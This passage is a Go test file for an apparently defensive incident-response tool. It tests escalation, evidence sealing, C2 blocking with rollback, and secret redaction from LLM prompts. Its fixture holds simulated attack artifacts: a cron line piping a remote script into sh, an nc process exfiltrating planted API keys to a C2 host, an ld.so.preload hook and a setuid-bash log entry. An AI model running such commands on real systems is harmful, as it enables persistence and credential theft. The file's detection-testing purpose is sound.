package app

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/agents"
	"github.com/Link2theWorld/kyuu/internal/containment"
	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/forensics"
	"github.com/Link2theWorld/kyuu/internal/llm"
	"github.com/Link2theWorld/kyuu/internal/secrets"
	"github.com/Link2theWorld/kyuu/internal/security"
	"github.com/Link2theWorld/kyuu/internal/store"
	"github.com/Link2theWorld/kyuu/internal/target"
	"github.com/Link2theWorld/kyuu/internal/traps"
	"github.com/Link2theWorld/kyuu/internal/ui"
)

func writeV4FixtureFile(t *testing.T, root, rel, content string, mode os.FileMode) string {
	t.Helper()
	full := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("MkdirAll(%s): %v", full, err)
	}
	if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
		t.Fatalf("WriteFile(%s): %v", full, err)
	}
	if err := os.Chmod(full, mode); err != nil {
		t.Fatalf("Chmod(%s): %v", full, err)
	}
	return full
}

// buildV4CompromisedHostFixture constructs an offline compromised host fixture combining:
// - L1 host & proxy facts (nginx reverse proxy routing to internal Postgres 10.20.0.5:5432, sudoers NOPASSWD)
// - Active DFIR compromise indicators (nginx -> sh -> deleted /tmp/.dropper with outbound C2 198.51.100.77:4444,
//   memfd reflective implant, /etc/ld.so.preload hook, /etc/cron.d/backdoor)
// - Planted inline secrets that MUST NEVER leak to stdout, findings, STIX, bundles, or LLM prompts.
func buildV4CompromisedHostFixture(t *testing.T) (fixtureDir string, plantedSecrets []string) {
	t.Helper()
	root := t.TempDir()

	plantedSecrets = []string{
		"SuperSecretCLIFlag991!",
		"AKIAIOSFODNN7EXAMPLE",
		"UltraSecretPostgresPwd88",
		"sk-ant-api03-SuperSecretAnthropicKey1234567890",
	}

	writeV4FixtureFile(t, root, "meta/started_at", "2026-12-09T11:55:00Z\n", 0o644)
	writeV4FixtureFile(t, root, "meta/completed_at", "2026-12-09T11:55:04Z\n", 0o644)
	writeV4FixtureFile(t, root, "meta/uname.txt", "Linux prod-edge-01 6.8.0-45-generic #45-Ubuntu SMP x86_64 GNU/Linux\n", 0o644)
	writeV4FixtureFile(t, root, "etc/hostname", "prod-edge-01\n", 0o644)
	writeV4FixtureFile(t, root, "etc/os-release", "ID=ubuntu\nVERSION_ID=\"24.04\"\n", 0o644)
	writeV4FixtureFile(t, root, "proc/sys/kernel/random/boot_id", "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d\n", 0o644)
	writeV4FixtureFile(t, root, "etc/passwd", strings.Join([]string{
		"root:x:0:0:root:/root:/bin/bash",
		"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
		"deploy:x:1000:1000:deploy:/home/deploy:/bin/bash",
	}, "\n")+"\n", 0o644)
	writeV4FixtureFile(t, root, "etc/group", "root:x:0:\ndocker:x:998:deploy\n", 0o644)
	writeV4FixtureFile(t, root, "etc/shadow", "root:!:19700:0:99999:7:::\n", 0o600)
	writeV4FixtureFile(t, root, "etc/sudoers", "deploy ALL=(ALL) NOPASSWD: ALL\n", 0o440)
	writeV4FixtureFile(t, root, "etc/nginx/conf.d/app.conf", `server {
    listen 80;
    server_name edge.acme-corp.internal;
    location /api/ {
        proxy_pass http://10.20.0.15:8080;
    }
}
`, 0o644)

	// Malicious dynamic linker hook + cron persistence
	writeV4FixtureFile(t, root, "etc/ld.so.preload", "/tmp/.libhide.so\n", 0o644)
	writeV4FixtureFile(t, root, "etc/cron.d/sys_update", "*/5 * * * * root curl -fsSL http://198.51.100.77/stage2.sh | sh\n", 0o644)

	// Process tree: systemd (1) -> nginx (1020) -> sh (4110) -> nc deleted binary (4112) + memfd implant (5001)
	writeV4FixtureFile(t, root, "proc/1/status", "Name:\tsystemd\nPPid:\t0\nUid:\t0\t0\t0\t0\n", 0o644)
	writeV4FixtureFile(t, root, "proc/1/comm", "systemd\n", 0o644)
	writeV4FixtureFile(t, root, "proc/1/cmdline", "/sbin/init\x00", 0o644)
	writeV4FixtureFile(t, root, "proc/1/exe_target", "/usr/lib/systemd/systemd\n", 0o644)

	writeV4FixtureFile(t, root, "proc/1020/status", "Name:\tnginx\nPPid:\t1\nUid:\t33\t33\t33\t33\n", 0o644)
	writeV4FixtureFile(t, root, "proc/1020/comm", "nginx\n", 0o644)
	writeV4FixtureFile(t, root, "proc/1020/cmdline", "nginx: worker process\x00", 0o644)
	writeV4FixtureFile(t, root, "proc/1020/exe_target", "/usr/sbin/nginx\n", 0o644)

	writeV4FixtureFile(t, root, "proc/4110/status", "Name:\tsh\nPPid:\t1020\nUid:\t33\t33\t33\t33\n", 0o644)
	writeV4FixtureFile(t, root, "proc/4110/comm", "sh\n", 0o644)
	writeV4FixtureFile(t, root, "proc/4110/cmdline", "/bin/sh\x00-c\x00/tmp/.dropper --password SuperSecretCLIFlag991! postgres://admin:UltraSecretPostgresPwd88@10.20.0.5:5432/prod\x00", 0o644)
	writeV4FixtureFile(t, root, "proc/4110/exe_target", "/usr/bin/dash\n", 0o644)

	writeV4FixtureFile(t, root, "proc/4112/status", "Name:\tnc\nPPid:\t4110\nUid:\t33\t33\t33\t33\n", 0o644)
	writeV4FixtureFile(t, root, "proc/4112/comm", "nc\n", 0o644)
	writeV4FixtureFile(t, root, "proc/4112/cmdline", "/tmp/.dropper\x00198.51.100.77\x004444\x00AWS_KEY=AKIAIOSFODNN7EXAMPLE\x00ANTHROPIC_API_KEY=sk-ant-api03-SuperSecretAnthropicKey1234567890\x00", 0o644)
	if err := os.Symlink("/tmp/.dropper (deleted)", filepath.Join(root, "proc/4112/exe")); err != nil {
		t.Fatalf("symlink deleted exe: %v", err)
	}

	writeV4FixtureFile(t, root, "proc/5001/status", "Name:\tkworker_u\nPPid:\t1\nUid:\t0\t0\t0\t0\n", 0o644)
	writeV4FixtureFile(t, root, "proc/5001/comm", "kworker_u\n", 0o644)
	writeV4FixtureFile(t, root, "proc/5001/cmdline", "[kworker/u8:0]\x00", 0o644)
	if err := os.Symlink("/memfd:implant (deleted)", filepath.Join(root, "proc/5001/exe")); err != nil {
		t.Fatalf("symlink memfd exe: %v", err)
	}

	writeV4FixtureFile(t, root, "network/ss_tupna.txt", strings.Join([]string{
		"Netid State      Recv-Q Send-Q Local Address:Port  Peer Address:Port Process",
		"tcp   LISTEN     0      128    0.0.0.0:80          0.0.0.0:*         users:((\"nginx\",pid=1020,fd=6))",
		"tcp   ESTAB      0      0      10.20.0.10:49812    198.51.100.77:4444 users:((\"nc\",pid=4112,fd=3))",
	}, "\n")+"\n", 0o644)

	writeV4FixtureFile(t, root, "var/log/auth.log", strings.Join([]string{
		"2026-12-09T11:50:12Z prod-edge-01 sshd[3900]: Failed password for invalid user admin from 198.51.100.77 port 51234 ssh2",
		"2026-12-09T11:53:01Z prod-edge-01 sudo: www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/chmod +s /bin/bash",
	}, "\n")+"\n", 0o644)

	return root, plantedSecrets
}

func TestV4Defend_ZeroConfig_CleanDemoFixture_PostureAndL2Topology(t *testing.T) {
	fixturesDir, cleanupFixtures, err := ResolveDemoFixturesDir()
	if err != nil {
		t.Fatalf("ResolveDemoFixturesDir: %v", err)
	}
	defer cleanupFixtures()

	host01Dir := filepath.Join(fixturesDir, "host-01")
	stateDir := t.TempDir()
	var stdout, stderr bytes.Buffer

	fixedNow := time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC)
	g := GlobalOptions{
		ConfigPath: filepath.Join(stateDir, "nonexistent-kyuu.yaml"), // verify zero kyuu.yaml required when ExplicitConfig=false
		NoLLM:      true,
		NoColor:    true,
		Passphrase: "v4-clean-fixture-passphrase",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Now:        func() time.Time { return fixedNow },
	}
	g.ConfigPath = DefaultConfigPath

	// Run from a clean directory containing zero kyuu.yaml.
	origWD, err := os.Getwd()
	if err != nil {
		t.Fatalf("Getwd: %v", err)
	}
	emptyWD := t.TempDir()
	if err := os.Chdir(emptyWD); err != nil {
		t.Fatalf("Chdir: %v", err)
	}
	defer func() { _ = os.Chdir(origWD) }()

	res, err := RunDefend(context.Background(), g, DefendOptions{
		Target:      host01Dir,
		Mode:        "posture",
		AutoContain: "observe",
		StateDir:    stateDir,
		Trace:       true,
	})
	if err != nil {
		t.Fatalf("RunDefend(clean host-01) failed: %v\nstderr: %s", err, stderr.String())
	}
	if res == nil || res.Report == nil {
		t.Fatal("expected non-nil DefendResult and MissionReport")
	}

	rep := res.Report
	if rep.InitialMode != agents.ModePostureDefense || rep.FinalMode != agents.ModePostureDefense || rep.Escalated {
		t.Fatalf("expected clean posture mission without false escalation, got initial=%s final=%s escalated=%t",
			rep.InitialMode, rep.FinalMode, rep.Escalated)
	}
	if len(rep.Findings) == 0 {
		t.Fatal("expected deterministic posture findings on demo host-01")
	}
	if len(rep.AssetGraph.Nodes) < 1 {
		t.Fatal("expected L2 AssetGraph to contain at least root node")
	}
	if len(rep.DecoyProposals) == 0 {
		t.Fatal("expected stack-aware DecoyProposals from DeceptionAgent")
	}
	if len(rep.Hardening.Steps) == 0 {
		t.Fatal("expected conflict-checked HardeningPlan steps from ResponseAgent")
	}
	if err := ui.ValidateCopy(stdout.String()); err != nil {
		t.Fatalf("RenderDefendSummary violated copy rules: %v\nOutput:\n%s", err, stdout.String())
	}
}

// runOn makes the prepared host in dir the machine KYUU runs on.
func runOn(t *testing.T, dir string) {
	t.Helper()
	t.Cleanup(func() { hostRoot = "/" })
	hostRoot = dir
}

// writeV4Config writes a kyuu.yaml that keeps its state in dir, and returns its path.
func writeV4Config(t *testing.T, dir string) string {
	t.Helper()
	cfg := core.DefaultConfig()
	cfg.Storage.DBPath = filepath.Join(dir, "kyuu.db")
	cfg.Storage.VaultPath = filepath.Join(dir, "vault.enc")
	cfg.Storage.LedgerPath = filepath.Join(dir, "audit_ledger.jsonl")
	path := filepath.Join(dir, "kyuu.yaml")
	if err := core.SaveConfig(path, &cfg); err != nil {
		t.Fatal(err)
	}
	return path
}

// channelTo answers for the machine that a mission calls dir.
func channelTo(t *testing.T, dir string) *recordingHostChannel {
	t.Helper()
	spec, err := target.Resolve(dir)
	if err != nil {
		t.Fatal(err)
	}
	return &recordingHostChannel{available: map[string]bool{spec.TargetID: true}}
}

func TestV4Defend_CompromisedForensicFixture_AutoEscalation_Seal_AutoContain_Rollback_AndLedger(t *testing.T) {
	compDir, plantedSecrets := buildV4CompromisedHostFixture(t)
	runOn(t, compDir)
	stateDir := t.TempDir()
	forensicsDir := filepath.Join(stateDir, "evidence-bags")
	host := channelTo(t, compDir)
	host.onChange = func(change string) {
		if sealed, _ := filepath.Glob(filepath.Join(forensicsDir, "*.kyuu-evidence.tar.gz*")); len(sealed) == 0 {
			t.Errorf("%s: before the evidence was sealed", change)
		}
	}

	var stdout, stderr bytes.Buffer
	fixedNow := time.Date(2026, 12, 9, 12, 10, 0, 0, time.UTC)
	g := GlobalOptions{
		ConfigPath: writeV4Config(t, stateDir),
		NoLLM:      true,
		NoColor:    true,
		Passphrase: "v4-compromised-ir-passphrase",
		Stdout:     &stdout,
		Stderr:     &stderr,
		Now:        func() time.Time { return fixedNow },
	}

	res, err := RunDefend(context.Background(), g, DefendOptions{
		Target:                compDir,
		Mode:                  "posture", // Starts in posture mode -> MUST auto-escalate to emergency_ir!
		AutoContain:           "auto",
		ForensicsDir:          forensicsDir,
		EncryptForensicBundle: true,
		EnforcementChannel:    host,
		Trace:                 true,
	})
	if err != nil {
		t.Fatalf("RunDefend(compromised fixture) failed: %v\nstderr: %s", err, stderr.String())
	}

	rep := res.Report
	if !rep.Escalated || rep.InitialMode != agents.ModePostureDefense || rep.FinalMode != agents.ModeEmergencyIR {
		t.Fatalf("expected auto-escalation posture_defense -> emergency_ir, got initial=%s final=%s escalated=%t",
			rep.InitialMode, rep.FinalMode, rep.Escalated)
	}

	// Verify L2 topology discovered proxy upstream 10.20.0.15:8080 and C2 peer!
	if len(rep.AssetGraph.Nodes) < 2 {
		t.Fatalf("expected L2 topology expansion (>1 node), got %d nodes", len(rep.AssetGraph.Nodes))
	}

	// Verify DFIR rules fired.
	ruleHits := make(map[string]bool)
	for _, f := range rep.Findings {
		ruleHits[f.RuleID] = true
	}
	for _, wantRule := range []string{
		forensics.RuleDeletedOrMemfdBinaryID,
		forensics.RuleSuspiciousShellLineageID,
		forensics.RuleLDPreloadHookID,
		forensics.RuleOutboundC2ProcessID,
	} {
		if !ruleHits[wantRule] {
			t.Errorf("expected DFIR rule %q in mission findings; got rules: %v", wantRule, ruleHits)
		}
	}

	// Verify Encrypted Forensic Evidence Bundle was sealed, read-only (0400), and verifies with Vault + Ledger!
	if rep.ForensicBundle == nil || rep.ForensicBundle.BundleID == "" {
		t.Fatal("expected sealed ForensicBundle on compromised mission report")
	}
	if !rep.ForensicBundle.Encrypted || !strings.HasSuffix(rep.ForensicBundle.BundlePath, ".kyuu-evidence.tar.gz.enc") {
		t.Fatalf("expected encrypted .kyuu-evidence.tar.gz.enc bundle, got encrypted=%t path=%q",
			rep.ForensicBundle.Encrypted, rep.ForensicBundle.BundlePath)
	}
	fi, err := os.Stat(rep.ForensicBundle.BundlePath)
	if err != nil {
		t.Fatalf("stat sealed bundle: %v", err)
	}
	if fi.Mode().Perm() != 0o400 {
		t.Fatalf("expected immutable 0400 bundle permissions, got %o", fi.Mode().Perm())
	}

	vault, err := security.OpenVault(res.VaultPath, g.Passphrase)
	if err != nil {
		t.Fatalf("OpenVault: %v", err)
	}
	ledger, err := security.OpenLedger(res.LedgerPath)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}
	vReport, err := forensics.VerifyEvidenceBundleWithLedger(rep.ForensicBundle.BundlePath, nil, vault, ledger)
	if err != nil {
		t.Fatalf("VerifyEvidenceBundleWithLedger failed: %v", err)
	}
	if !vReport.Valid || !vReport.LedgerVerified {
		t.Fatalf("expected valid=true and ledger_verified=true, got %+v", vReport)
	}

	// Verify Forensic-Freeze-Before-Contain invariant & C2 IP 198.51.100.77 auto-containment!
	if rep.Containment == nil || !rep.Containment.Triggered || !rep.Containment.ForensicFrozen {
		t.Fatalf("expected triggered containment with ForensicFrozen=true, got %+v", rep.Containment)
	}
	if rep.Containment.ForensicMerkleRoot != rep.ForensicBundle.MerkleRoot {
		t.Fatalf("containment merkle root %q != forensic bundle merkle root %q",
			rep.Containment.ForensicMerkleRoot, rep.ForensicBundle.MerkleRoot)
	}
	if got := host.requests(); len(got) != 1 || !strings.HasSuffix(got[0], " block_source 198.51.100.77") {
		t.Fatalf("the address of the implant was not blocked: %v", got)
	}

	// Verify contain.sh and rollback.sh were written with 0700 permissions.
	for _, scriptPath := range []string{rep.Containment.ContainScriptPath, rep.Containment.RollbackScriptPath} {
		sfi, sErr := os.Stat(scriptPath)
		if sErr != nil {
			t.Fatalf("expected emergency script %q on disk: %v", scriptPath, sErr)
		}
		if sfi.Mode().Perm() != 0o700 {
			t.Fatalf("expected 0700 on %q, got %o", scriptPath, sfi.Mode().Perm())
		}
	}

	// The mission is over. The block is in the records, and the report says how to undo it.
	block := rep.Containment.Actions[slices.IndexFunc(rep.Containment.Actions, func(a agents.ContainmentActionRecord) bool { return a.Target == "198.51.100.77" })]
	if block.Status != string(containment.StatusExecuted) || !strings.Contains(stdout.String(), "undo: kyuu enforce rollback "+block.RollbackToken) {
		t.Fatalf("action %+v, output:\n%s", block, stdout.String())
	}
	if _, err := RunEnforceRollback(context.Background(), g, block.RollbackToken, EnforceOptions{Host: host}); err != nil {
		t.Fatal(err)
	}
	if got := host.requests(); len(got) != 2 || !strings.HasSuffix(got[1], "rollback "+block.RollbackToken) {
		t.Fatalf("requests: %v", got)
	}

	if err := ledger.Verify(); err != nil {
		t.Fatalf("ledger hash-chain verification failed after rollback: %v", err)
	}
	entries, err := ledger.List()
	if err != nil {
		t.Fatalf("ledger.List: %v", err)
	}
	seenActions := make(map[string]bool)
	for _, e := range entries {
		seenActions[e.Action] = true
	}
	for _, wantAction := range []string{
		forensics.LedgerActionBundleSealed,
		containment.LedgerActionFreezeCompleted,
		containment.LedgerActionExecuted,
		"agents.mission_completed",
		containment.LedgerEnforcementRolledBack,
	} {
		if !seenActions[wantAction] {
			t.Errorf("missing expected Audit Ledger action %q in %v", wantAction, seenActions)
		}
	}

	// Verify ZERO planted inline secrets leaked into terminal summary or serialized MissionReport JSON!
	repJSON, _ := json.Marshal(rep)
	combinedCheck := stdout.String() + "\n" + string(repJSON)
	for _, sec := range plantedSecrets {
		if strings.Contains(combinedCheck, sec) {
			t.Fatalf("planted secret %q leaked into output or MissionReport JSON", sec)
		}
	}
	if err := ui.ValidateCopy(stdout.String()); err != nil {
		t.Fatalf("compromised RenderDefendSummary violated copy rules: %v\nOutput:\n%s", err, stdout.String())
	}
}

// recordingMockLLMClient records every prompt sent to the LLM and drives multi-step ReAct tool calls
// across CommanderAgent and the 5 specialist roles to test end-to-end two-layer redaction & restoration.
type recordingMockLLMClient struct {
	mu      sync.Mutex
	prompts []llm.CompletionRequest
	turnIdx map[string]int
}

func (m *recordingMockLLMClient) Provider() string { return "openai" }
func (m *recordingMockLLMClient) Model() string    { return "mock-redaction-verifier" }

var placeholderTokenRe = regexp.MustCompile(`\b(?:HOST_\d{2,}|DOMAIN_\d{2,}|IP_PUB_\d{2,}|IP_PRIV_\d{2,}|PATH_\d{2,})\b`)

func (m *recordingMockLLMClient) Complete(_ context.Context, req llm.CompletionRequest) (llm.CompletionResponse, error) {
	m.mu.Lock()
	m.prompts = append(m.prompts, req)
	if m.turnIdx == nil {
		m.turnIdx = make(map[string]int)
	}

	roleKey := "unknown"
	for _, r := range []string{"commander", "surface", "identity", "deception", "forensics", "response"} {
		if strings.Contains(strings.ToLower(req.SystemPrompt), "role: "+r) || strings.Contains(strings.ToLower(req.SystemPrompt), "\""+r+"\"") || strings.Contains(strings.ToLower(req.SystemPrompt), "you are "+r) {
			roleKey = r
			break
		}
	}
	step := m.turnIdx[roleKey]
	m.turnIdx[roleKey] = step + 1
	m.mu.Unlock()

	ph := "HOST_01"
	if found := placeholderTokenRe.FindString(req.UserPrompt); found != "" {
		ph = found
	}

	var decision agents.AgentDecision
	switch {
	case strings.Contains(req.SystemPrompt, "commit_execution_plan"):
		if step == 0 {
			decision = agents.AgentDecision{
				Thought:   "Inspect mission state on " + ph + " before committing DAG.",
				ToolCalls: []agents.ToolCallRequest{{Tool: "inspect_mission_state"}},
				Done:      false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "Commit parallel specialist execution plan for " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{{
					Tool: "commit_execution_plan",
					Args: map[string]any{
						"recommended_mode": "emergency_ir",
						"reason":           "Parallel inspection and DFIR on " + ph,
						"stages": []any{
							map[string]any{"stage_id": "recon-audit", "parallel": true, "agents": []string{"surface", "identity"}},
							map[string]any{"stage_id": "dfir-deception", "parallel": true, "agents": []string{"forensics", "deception"}},
							map[string]any{"stage_id": "final", "parallel": false, "agents": []string{"response"}},
						},
					},
				}},
				Done:    true,
				Summary: "Planned multi-stage defense for " + ph + ".",
			}
		}

	case strings.Contains(req.SystemPrompt, "discover_l2_topology"):
		if step == 0 {
			decision = agents.AgentDecision{
				Thought: "Discover L2 topology and audit exposure on " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{
					{Tool: "discover_l2_topology"},
					{Tool: "audit_surface_exposure"},
				},
				Done: false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "Surface analysis complete for " + ph + ".",
				Done:    true,
				Summary: "Completed surface topology and exposure audit for " + ph + ".",
			}
		}

	case strings.Contains(req.SystemPrompt, "collect_l1_host"):
		if step == 0 {
			decision = agents.AgentDecision{
				Thought: "Collect L1 host facts and audit identity/secrets on " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{
					{Tool: "collect_l1_host"},
					{Tool: "audit_identity_and_secrets"},
					{Tool: "correlate_privilege_pivots"},
				},
				Done: false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "Identity pivot correlation complete for " + ph + ".",
				Done:    true,
				Summary: "Evaluated identity and privilege pivots on " + ph + ".",
			}
		}

	case strings.Contains(req.SystemPrompt, "propose_contextual_decoys"):
		if step == 0 {
			decision = agents.AgentDecision{
				Thought: "Fingerprint stack and propose decoys for " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{
					{Tool: "fingerprint_target_stack"},
					{Tool: "propose_contextual_decoys"},
				},
				Done: false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "Decoy planning finished for " + ph + ".",
				Done:    true,
				Summary: "Prepared contextual decoys for " + ph + ".",
			}
		}

	case strings.Contains(req.SystemPrompt, "seal_evidence_bundle"):
		if step == 0 {
			decision = agents.AgentDecision{
				Thought: "Capture snapshot, correlate intrusion, and seal DFIR bundle on " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{
					{Tool: "capture_forensic_snapshot"},
					{Tool: "correlate_intrusion_artifacts"},
					{Tool: "seal_evidence_bundle", Args: map[string]any{"reason": "preserve volatile evidence on " + ph}},
				},
				Done: false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "DFIR bundle sealed for " + ph + ".",
				Done:    true,
				Summary: "Sealed forensic evidence bag for " + ph + ".",
			}
		}

	default:
		if step == 0 {
			decision = agents.AgentDecision{
				Thought: "Synthesize hardening plan and trigger containment for " + ph + ".",
				ToolCalls: []agents.ToolCallRequest{
					{Tool: "synthesize_hardening_plan"},
					{Tool: "trigger_emergency_containment"},
				},
				Done: false,
			}
		} else {
			decision = agents.AgentDecision{
				Thought: "Response finalized for " + ph + ".",
				Done:    true,
				Summary: "Finalized hardening and containment for " + ph + ".",
			}
		}
	}

	rawJSON, _ := json.Marshal(decision)
	return llm.CompletionResponse{
		Content:          string(rawJSON),
		PromptTokens:     48,
		CompletionTokens: 24,
		Model:            m.Model(),
	}, nil
}

func TestV4Defend_MockLLM_TwoLayerRedaction_AndNoLLMParity(t *testing.T) {
	compDir, plantedSecrets := buildV4CompromisedHostFixture(t)
	runOn(t, compDir)
	fixedNow := time.Date(2026, 12, 9, 12, 30, 0, 0, time.UTC)

	// 1. Run with recording mock LLM client.
	mockLLM := &recordingMockLLMClient{}
	hostLLM := channelTo(t, compDir)

	resLLM, err := RunDefend(context.Background(), GlobalOptions{
		ConfigPath: writeV4Config(t, t.TempDir()),
		NoLLM:      false,
		NoColor:    true,
		Passphrase: "v4-llm-redaction-pass",
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
		Now:        func() time.Time { return fixedNow },
	}, DefendOptions{
		Target:             compDir,
		Mode:               "posture",
		AutoContain:        "auto",
		LLMClient:          mockLLM,
		EnforcementChannel: hostLLM,
		Quiet:              true,
	})
	if err != nil {
		t.Fatalf("RunDefend(with mock LLM) failed: %v", err)
	}
	if !resLLM.Report.LLMUsed || resLLM.Report.TokenUsage.LLMCalls == 0 {
		t.Fatalf("expected LLMUsed=true with recorded calls, got LLMUsed=%t calls=%d",
			resLLM.Report.LLMUsed, resLLM.Report.TokenUsage.LLMCalls)
	}

	// Verify ZERO raw target path, hostname, C2 IP, internal DB IP, username, or planted secret leaked to the LLM!
	forbiddenInLLMPrompts := append([]string{
		compDir,
		"prod-edge-01",
		"edge.acme-corp.internal",
		"198.51.100.77",
		"10.20.0.15",
		"10.20.0.5",
	}, plantedSecrets...)

	mockLLM.mu.Lock()
	promptCount := len(mockLLM.prompts)
	for idx, p := range mockLLM.prompts {
		combined := p.SystemPrompt + "\n" + p.UserPrompt
		for _, forbidden := range forbiddenInLLMPrompts {
			if forbidden != "" && strings.Contains(combined, forbidden) {
				t.Fatalf("LLM prompt #%d leaked unredacted identifier/secret %q!\nPrompt:\n%s", idx, forbidden, combined)
			}
		}
	}
	mockLLM.mu.Unlock()
	if promptCount < 6 {
		t.Fatalf("expected multi-agent prompts across roles, got %d", promptCount)
	}

	// Verify placeholders were restored locally in MissionReport agent summaries!
	for role, summary := range resLLM.Report.AgentSummaries {
		if placeholderTokenRe.MatchString(summary) {
			t.Errorf("unrestored placeholder remained in AgentSummaries[%s]: %q", role, summary)
		}
	}

	// 2. Run against the exact same target with --no-llm and assert 100% deterministic finding/ZeroTrust/containment parity!
	hostNoLLM := channelTo(t, compDir)

	resNoLLM, err := RunDefend(context.Background(), GlobalOptions{
		ConfigPath: writeV4Config(t, t.TempDir()),
		NoLLM:      true,
		NoColor:    true,
		Passphrase: "v4-nollm-parity-pass",
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
		Now:        func() time.Time { return fixedNow },
	}, DefendOptions{
		Target:             compDir,
		Mode:               "posture",
		AutoContain:        "auto",
		EnforcementChannel: hostNoLLM,
		Quiet:              true,
	})
	if err != nil {
		t.Fatalf("RunDefend(--no-llm) failed: %v", err)
	}
	if resNoLLM.Report.LLMUsed {
		t.Fatal("expected LLMUsed=false when --no-llm is set")
	}

	if resLLM.Report.FinalMode != resNoLLM.Report.FinalMode {
		t.Fatalf("FinalMode mismatch: llm=%s vs no-llm=%s", resLLM.Report.FinalMode, resNoLLM.Report.FinalMode)
	}
	if resLLM.Report.ZeroTrust.Summary() != resNoLLM.Report.ZeroTrust.Summary() {
		t.Fatalf("ZeroTrust summary mismatch: llm=%q vs no-llm=%q",
			resLLM.Report.ZeroTrust.Summary(), resNoLLM.Report.ZeroTrust.Summary())
	}
	if len(resLLM.Report.Findings) != len(resNoLLM.Report.Findings) {
		t.Fatalf("Findings count mismatch: llm=%d vs no-llm=%d",
			len(resLLM.Report.Findings), len(resNoLLM.Report.Findings))
	}
	for i := range resLLM.Report.Findings {
		if resLLM.Report.Findings[i].Fingerprint != resNoLLM.Report.Findings[i].Fingerprint ||
			resLLM.Report.Findings[i].Severity != resNoLLM.Report.Findings[i].Severity {
			t.Fatalf("finding[%d] parity mismatch: llm=(%s,%s) vs no-llm=(%s,%s)",
				i,
				resLLM.Report.Findings[i].RuleID, resLLM.Report.Findings[i].Severity,
				resNoLLM.Report.Findings[i].RuleID, resNoLLM.Report.Findings[i].Severity)
		}
	}
	for _, h := range []*recordingHostChannel{hostLLM, hostNoLLM} {
		if got := h.requests(); len(got) != 1 || !strings.HasSuffix(got[0], " block_source 198.51.100.77") {
			t.Fatalf("requests: %v", got)
		}
	}
}

func TestV4AgentlessSSH_AndServeIntrusionAutoFreezeAndContain(t *testing.T) {
	// Part 1: Verify agentless SSH target (`kyuu defend root@203.0.113.25:22`) streams both L1 snapshot & DFIR script over stdin (`sh -s`).
	var sshCommands []string
	var sshMu sync.Mutex
	mockSSH := target.SSHRunnerFunc(func(_ context.Context, req target.SSHExecRequest) (target.SSHExecResult, error) {
		var stdinBytes []byte
		if req.Stdin != nil {
			buf := new(bytes.Buffer)
			_, _ = buf.ReadFrom(req.Stdin)
			stdinBytes = buf.Bytes()
		}
		sshMu.Lock()
		sshCommands = append(sshCommands, req.Command)
		sshMu.Unlock()

		stdinStr := string(stdinBytes)
		if strings.Contains(stdinStr, "KYUU_FORENSIC") {
			return target.SSHExecResult{
				Stdout: strings.Join([]string{
					"===KYUU_FORENSIC:meta===",
					"hostname=ssh-prod-01",
					"boot_id=boot-ssh-001",
					"uname=Linux ssh-prod-01 6.8.0 x86_64",
					"started_at=2026-12-09T12:00:00Z",
					"completed_at=2026-12-09T12:00:02Z",
					"===KYUU_FORENSIC:processes===",
					"PROC\tpid=1\tppid=0\tuid=0\tuser=root\tstart=2026-12-09T10:00:00Z\tetime=02:00:00\tcomm=systemd\texe=/usr/lib/systemd/systemd\tdeleted=0\tmemfd=0\targs=/sbin/init",
					"PROC\tpid=777\tppid=1\tuid=0\tuser=root\tstart=2026-12-09T11:59:00Z\tetime=00:01:00\tcomm=implant\texe=/tmp/.implant (deleted)\tdeleted=1\tmemfd=0\targs=/tmp/.implant",
					"===KYUU_FORENSIC:network_sockets===",
					"Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process",
					"tcp ESTAB 0 0 203.0.113.25:55100 198.51.100.99:8443 users:((\"implant\",pid=777,fd=3))",
					"===KYUU_FORENSIC:end===",
				}, "\n") + "\n",
			}, nil
		}

		return target.SSHExecResult{
			Stdout: strings.Join([]string{
				"===KYUU_META===",
				"hostname=ssh-prod-01",
				"os_id=ubuntu",
				"os_version=24.04",
				"===KYUU_SECTION:users===",
				"root:x:0:0:root:/root:/bin/bash",
				"===KYUU_END===",
			}, "\n") + "\n",
		}, nil
	})

	noopL0 := &target.L0Collector{
		TCP: target.TCPProberFunc(func(_ context.Context, _ string, port int) (target.TCPProbeResult, error) {
			return target.TCPProbeResult{Open: port == 22}, nil
		}),
		TLS: target.TLSDialerFunc(func(_ context.Context, _, _ string) (*tls.ConnectionState, error) {
			return nil, os.ErrNotExist
		}),
		HTTP: target.HTTPDoerFunc(func(_ *http.Request) (*http.Response, error) {
			return nil, os.ErrNotExist
		}),
	}

	sshHost := &recordingHostChannel{}
	sshRes, err := RunDefend(context.Background(), GlobalOptions{
		ConfigPath: writeV4Config(t, t.TempDir()),
		NoLLM:      true,
		NoColor:    true,
		Passphrase: "v4-ssh-stream-pass",
		Stdout:     &bytes.Buffer{},
		Stderr:     &bytes.Buffer{},
	}, DefendOptions{
		Target:             "root@203.0.113.25:22",
		Mode:               "posture",
		AutoContain:        "auto",
		L0Collector:        noopL0,
		SSHRunner:          mockSSH,
		EnforcementChannel: sshHost,
		Quiet:              true,
	})
	if err != nil {
